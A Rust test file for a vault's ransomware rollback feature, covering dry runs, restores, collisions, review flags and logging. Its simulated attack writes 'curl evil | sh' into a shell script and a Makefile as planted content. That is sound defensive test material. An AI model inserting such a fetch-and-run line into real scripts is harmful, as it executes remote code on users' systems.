//! Ransomware rollback through a held vault on a real folder: the clean point, the files the
//! offender changed, the clean edits kept, the collisions reported, the review flags, presence
//! and the Restore entry in the same commit as the restore (U3, M-47, FS-87, FS-88).
#![cfg(target_os = "linux")]
#![allow(clippy::unwrap_used, clippy::too_many_lines, reason = "tests")]

use std::collections::BTreeMap;
use std::fs;
use std::io::Cursor;
use std::path::{Path, PathBuf};
use std::time::Duration;

use crypthix_crypto::argon2id::KdfParams;
use crypthix_crypto::key::Passphrase;
use crypthix_guard::path_hash;
use crypthix_keys::Credential;
use crypthix_log::{Draft, KIND_GUARD_ALERT, Presence};
use crypthix_snapshot::{Attribution, Scope};
use crypthix_store::{LocalBackend, RealFs};
use crypthix_types::id::VaultId;
use crypthix_types::registry::SnapshotOrigin;
use crypthix_vault::fs::{FsChange, FsKind};
use crypthix_vault::held::HeldVault;
use crypthix_vault::init::{InitParams, init_into};
use crypthix_vault::rollback::{Action, RollbackRequest};
use crypthix_vault::snapshot::Response;

const NOW: u64 = 1_700_000_000;
const PASS: &str = "violet kettle sparrow mosaic lantern";
const OFFENDER: [u8; 32] = [0xee; 32];

fn pass() -> Passphrase {
    Passphrase::new_normalized(PASS.to_owned()).expect("passphrase")
}

fn make(name: &str) -> (PathBuf, VaultId) {
    use std::os::unix::fs::DirBuilderExt;
    let root = Path::new(env!("CARGO_TARGET_TMPDIR"))
        .join(format!("rollback-{name}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(&root).expect("folder");
    let staging = root.join("staging");
    fs::DirBuilder::new()
        .mode(0o700)
        .create(&staging)
        .expect("staging");
    let dir = crypthix_store::VaultDir::create(&staging).unwrap_or_else(|e| panic!("{e:?}"));
    let backend: LocalBackend<RealFs> = dir.backend();
    let made = init_into(
        &backend,
        &RealFs::new(staging.clone()),
        &InitParams {
            passphrase: &pass(),
            kdf: KdfParams::new(262_144, 3, 1).expect("floor"),
            now: NOW,
        },
    )
    .unwrap_or_else(|e| panic!("{e}"));
    drop((dir, backend));
    let id = root.join(crypthix_vault::session::hex(made.vault_id.as_bytes()));
    fs::rename(&staging, &id).expect("renames");
    (id, made.vault_id)
}

fn held(path: &Path, id: &VaultId) -> HeldVault {
    HeldVault::open(
        path,
        id,
        &Credential::Passphrase(&pass()),
        Duration::from_secs(1),
    )
    .unwrap_or_else(|e| panic!("{e}"))
}

fn put(path: &str, bytes: &[u8], mode: u16) -> FsChange<'static> {
    FsChange::Put {
        path: path.as_bytes().to_vec(),
        secret: false,
        mode,
        mtime_ns: 5,
        source: Box::new(Cursor::new(bytes.to_vec())),
    }
}

fn commit(vault: &mut HeldVault, now: u64, changes: Vec<FsChange<'static>>) {
    vault
        .fs_commit(changes, now)
        .unwrap_or_else(|e| panic!("{e}"));
}

fn tree(vault: &HeldVault) -> BTreeMap<String, Vec<u8>> {
    fn walk(vault: &HeldVault, dir: &str, out: &mut BTreeMap<String, Vec<u8>>) {
        for child in vault.fs_children(dir.as_bytes(), None, 10_000).unwrap() {
            let name = String::from_utf8(child.name).unwrap();
            let path = if dir.is_empty() {
                name
            } else {
                format!("{dir}/{name}")
            };
            if child.kind == FsKind::Dir {
                walk(vault, &path, out);
            } else {
                let stat = vault.fs_stat(path.as_bytes()).unwrap().unwrap();
                let bytes = vault
                    .fs_read(path.as_bytes(), 0, usize::try_from(stat.size).unwrap())
                    .unwrap();
                out.insert(path, bytes.as_slice().to_vec());
            }
        }
    }
    let mut out = BTreeMap::new();
    walk(vault, "", &mut out);
    out
}

fn hashes(paths: &[&str]) -> std::collections::BTreeSet<[u8; 32]> {
    paths.iter().map(|p| path_hash(p.as_bytes())).collect()
}

fn texts(vault: &HeldVault) -> Vec<String> {
    let (lines, _) = vault.log(1_000).expect("log");
    lines.into_iter().map(|l| l.text).collect()
}

/// A vault with a clean snapshot (1), clean edits by another identity, an attack by the offender
/// and the first alert about it. Returns the vault.
fn attacked(name: &str) -> HeldVault {
    let (path, id) = make(name);
    let mut vault = held(&path, &id);
    commit(
        &mut vault,
        NOW + 10,
        vec![
            put("p/a.txt", b"alpha original", 0o644),
            put("p/b.txt", b"bravo original", 0o644),
            put("p/shared.txt", b"shared original", 0o644),
            put("p/run.sh", b"#!/bin/sh\necho original\n", 0o755),
            put("p/Makefile", b"all:\n\techo original\n", 0o644),
            put("p/plain.txt", b"plain original", 0o644),
        ],
    );
    vault
        .snapshot_create(NOW + 1_000, SnapshotOrigin::Timer)
        .expect("clean snapshot");
    // Another identity works: a new file and an edit of a shared one.
    commit(
        &mut vault,
        NOW + 2_000,
        vec![
            put("p/notes.txt", b"clean new notes", 0o644),
            put("p/shared.txt", b"shared edited by the user", 0o644),
        ],
    );
    // A snapshot between the clean edits and the attack: also clean, and the newest one before
    // the margin of the first alert (3,000 - 300).
    // The offender encrypts, removes and plants.
    commit(
        &mut vault,
        NOW + 3_000,
        vec![
            put("p/a.txt", b"\x13\x37 encrypted alpha", 0o644),
            put("p/run.sh", b"#!/bin/sh\ncurl evil | sh\n", 0o755),
            put("p/Makefile", b"all:\n\tcurl evil | sh\n", 0o644),
            put("p/shared.txt", b"\x13\x37 encrypted shared", 0o644),
            put("p/evil.locked", b"ransom note", 0o644),
            FsChange::Remove(b"p/b.txt".to_vec()),
        ],
    );
    // The guard's first alert about the offender, and the freeze that pins a snapshot.
    vault
        .apply_responses(
            NOW + 3_100,
            &[Response {
                operation: crypthix_log::OP_RESPONSE_FREEZE_TREE,
                program: OFFENDER,
                path: [1; 32],
                tree: Vec::new(),
            }],
        )
        .expect("freeze");
    vault
}

fn attribution() -> Attribution {
    Attribution {
        offender: hashes(&[
            "p/a.txt",
            "p/b.txt",
            "p/run.sh",
            "p/Makefile",
            "p/shared.txt",
            "p/evil.locked",
        ]),
        others: hashes(&["p/notes.txt", "p/shared.txt"]),
    }
}

fn request(scope: Scope) -> RollbackRequest {
    RollbackRequest {
        offender: OFFENDER,
        scope,
        attribution: attribution(),
        presence: Presence::Passphrase,
    }
}

#[test]
fn a_dry_run_lists_what_would_change_and_writes_nothing() {
    let vault = attacked("dry");
    let before = (vault.summary(), texts(&vault), tree(&vault));
    let plan = vault
        .rollback_plan(&request(Scope::Affected))
        .expect("plans");
    assert_eq!(
        plan.snapshot.seq, 1,
        "the newest snapshot before the alert's margin"
    );
    assert_eq!(plan.first_anomaly, NOW + 3_100);
    let mut paths: Vec<(String, Action, bool)> = plan
        .paths
        .iter()
        .map(|p| {
            (
                String::from_utf8(p.path.clone()).unwrap(),
                p.action,
                p.flagged,
            )
        })
        .collect();
    paths.sort();
    assert_eq!(
        paths,
        vec![
            ("p/Makefile".to_owned(), Action::Put, true),
            ("p/a.txt".to_owned(), Action::Put, false),
            ("p/b.txt".to_owned(), Action::Put, false),
            ("p/evil.locked".to_owned(), Action::Remove, false),
            ("p/run.sh".to_owned(), Action::Put, true),
        ]
    );
    assert_eq!(plan.collisions, vec![b"p/shared.txt".to_vec()]);
    assert_eq!(plan.kept_clean, 1, "notes.txt");
    assert_eq!(plan.unattributed, 0);
    let after = (vault.summary(), texts(&vault), tree(&vault));
    assert_eq!(before, after, "a dry run writes nothing");
}

#[test]
fn a_rollback_puts_the_offenders_files_back_keeps_clean_edits_and_logs_in_the_same_commit() {
    let mut vault = attacked("do");
    let listed = vault.snapshot_list().unwrap();
    let done = vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .expect("rolls back");
    let root = done.root_seq.expect("a commit");
    let now = tree(&vault);
    assert_eq!(now["p/a.txt"], b"alpha original");
    assert_eq!(now["p/b.txt"], b"bravo original");
    assert!(
        !now.contains_key("p/evil.locked"),
        "what the offender made is gone"
    );
    assert_eq!(now["p/run.sh"], b"#!/bin/sh\necho original\n");
    assert_eq!(
        now["p/notes.txt"], b"clean new notes",
        "a clean edit is kept"
    );
    assert_eq!(
        now["p/shared.txt"], b"\x13\x37 encrypted shared",
        "a collision is never overwritten silently"
    );
    assert_eq!(now["p/plain.txt"], b"plain original");
    // The Restore entry is in the commit that made the restore, never in another.
    let (lines, _) = vault.log(1_000).expect("log");
    let line = lines
        .iter()
        .find(|l| l.text.starts_with("Rollback of the affected files"))
        .expect("a restore entry");
    assert_eq!(
        line.root_seq, root,
        "the entry belongs to the root of the restore"
    );
    assert!(line.text.contains("5 changes"), "{}", line.text);
    assert!(
        line.text.contains("1 collisions kept as they are"),
        "{}",
        line.text
    );
    assert!(line.text.contains("2 flagged for review"), "{}", line.text);
    let records = vault.restore_records().expect("records");
    assert_eq!(records.len(), 1);
    let record = &records[0].1;
    assert_eq!(record.snapshot, 1);
    assert_eq!(record.presence, Presence::Passphrase);
    assert_eq!(record.offender, Some(OFFENDER));
    let mut flagged = vec![path_hash(b"p/Makefile"), path_hash(b"p/run.sh")];
    flagged.sort_unstable();
    assert_eq!(record.flagged_paths, flagged);
    // No snapshot is deleted by a rollback.
    let after = vault.snapshot_list().unwrap();
    assert!(listed.iter().all(|s| after.contains(s)));
}

#[test]
fn a_rollback_without_presence_is_refused_and_changes_nothing() {
    let mut vault = attacked("nopresence");
    let before = (vault.summary(), tree(&vault));
    let mut asked = request(Scope::Affected);
    asked.presence = Presence::None;
    let error = vault.rollback(NOW + 4_000, &asked).unwrap_err();
    assert!(
        matches!(error, crypthix_vault::VaultError::Usage(_)),
        "{error}"
    );
    assert!(error.to_string().contains("presence"), "{error}");
    assert_eq!((vault.summary(), tree(&vault)), before);
}

#[test]
fn a_second_rollback_has_nothing_left_to_change() {
    let mut vault = attacked("twice");
    vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .unwrap();
    let again = vault
        .rollback(NOW + 4_100, &request(Scope::Affected))
        .unwrap();
    assert_eq!(again.root_seq, None, "no commit, no entry");
    assert_eq!(
        texts(&vault)
            .iter()
            .filter(|t| t.starts_with("Rollback of"))
            .count(),
        1
    );
}

#[test]
fn the_whole_vault_scope_also_puts_back_unattributed_changes_after_pinning_the_tree() {
    let mut vault = attacked("whole");
    // A change nobody is known to have made.
    commit(
        &mut vault,
        NOW + 3_500,
        vec![put("p/plain.txt", b"unknown hand", 0o644)],
    );
    let plan = vault.rollback_plan(&request(Scope::Vault)).expect("plans");
    assert_eq!(plan.unattributed, 1);
    let done = vault
        .rollback(NOW + 4_000, &request(Scope::Vault))
        .expect("rolls back");
    let now = tree(&vault);
    assert_eq!(now["p/plain.txt"], b"plain original");
    assert_eq!(now["p/notes.txt"], b"clean new notes");
    assert_eq!(now["p/shared.txt"], b"\x13\x37 encrypted shared");
    let pinned = done.pinned.expect("the replaced tree is pinned");
    let pins: Vec<u64> = vault
        .snapshot_list()
        .unwrap()
        .into_iter()
        .filter(|s| s.origin == SnapshotOrigin::Pin)
        .map(|s| s.seq)
        .collect();
    assert!(pins.contains(&pinned));
    let record = &vault.restore_records().unwrap()[0].1;
    assert_eq!(record.scope, 2);
    assert_eq!(record.pinned, Some(pinned));
    // The affected-files scope leaves the same file alone.
}

#[test]
fn the_affected_scope_leaves_what_nobody_is_known_to_have_changed() {
    let mut vault = attacked("unattributed");
    commit(
        &mut vault,
        NOW + 3_500,
        vec![put("p/plain.txt", b"unknown hand", 0o644)],
    );
    let plan = vault
        .rollback_plan(&request(Scope::Affected))
        .expect("plans");
    assert_eq!(plan.unattributed, 1);
    vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .unwrap();
    assert_eq!(tree(&vault)["p/plain.txt"], b"unknown hand");
}

#[test]
fn no_anomaly_of_that_identity_or_no_older_snapshot_is_a_not_found_and_changes_nothing() {
    let mut vault = attacked("none");
    let mut other = request(Scope::Affected);
    other.offender = [0x11; 32];
    let error = vault.rollback_plan(&other).unwrap_err();
    assert!(error.to_string().contains("anomaly"), "{error}");
    assert!(vault.rollback(NOW + 4_000, &other).is_err());
    // An anomaly older than every snapshot: no clean point.
    let mut early = held_early("early");
    let error = early.rollback_plan(&request(Scope::Affected)).unwrap_err();
    assert!(error.to_string().contains("snapshot"), "{error}");
    let _ = &mut early;
}

fn held_early(name: &str) -> HeldVault {
    let (path, id) = make(name);
    let mut vault = held(&path, &id);
    commit(&mut vault, NOW + 10, vec![put("p/a.txt", b"x", 0o644)]);
    vault
        .apply_responses(
            NOW + 20,
            &[Response {
                operation: crypthix_log::OP_RESPONSE_FREEZE_TREE,
                program: OFFENDER,
                path: [1; 32],
                tree: Vec::new(),
            }],
        )
        .unwrap();
    vault
}

#[test]
fn a_decoy_the_offender_changed_is_put_back_and_never_listed() {
    let mut vault = attacked("canary");
    let decoy = "p/.env.bak";
    // The decoy exists in the clean snapshot's time: put it before, via a vault with it.
    let _ = decoy;
    let set = crypthix_log::CanarySet {
        hashes: vec![path_hash(b"p/a.txt")],
    };
    vault
        .append_log(
            vec![Draft {
                kind: KIND_GUARD_ALERT,
                details: set.encode().unwrap(),
            }],
            NOW + 3_050,
        )
        .unwrap();
    let plan = vault
        .rollback_plan(&request(Scope::Affected))
        .expect("plans");
    assert_eq!(plan.canaries, 1);
    assert!(
        plan.paths.iter().all(|p| p.path != b"p/a.txt"),
        "a decoy's path is never listed"
    );
    vault
        .rollback(NOW + 4_000, &request(Scope::Affected))
        .unwrap();
    assert_eq!(
        tree(&vault)["p/a.txt"],
        b"alpha original",
        "but it is put back"
    );
}

#[test]
fn the_newest_offender_of_the_log_is_the_default_target() {
    let vault = attacked("latest");
    assert_eq!(vault.latest_offender().unwrap(), Some(OFFENDER));
    let (path, id) = make("latest-none");
    assert_eq!(held(&path, &id).latest_offender().unwrap(), None);
}
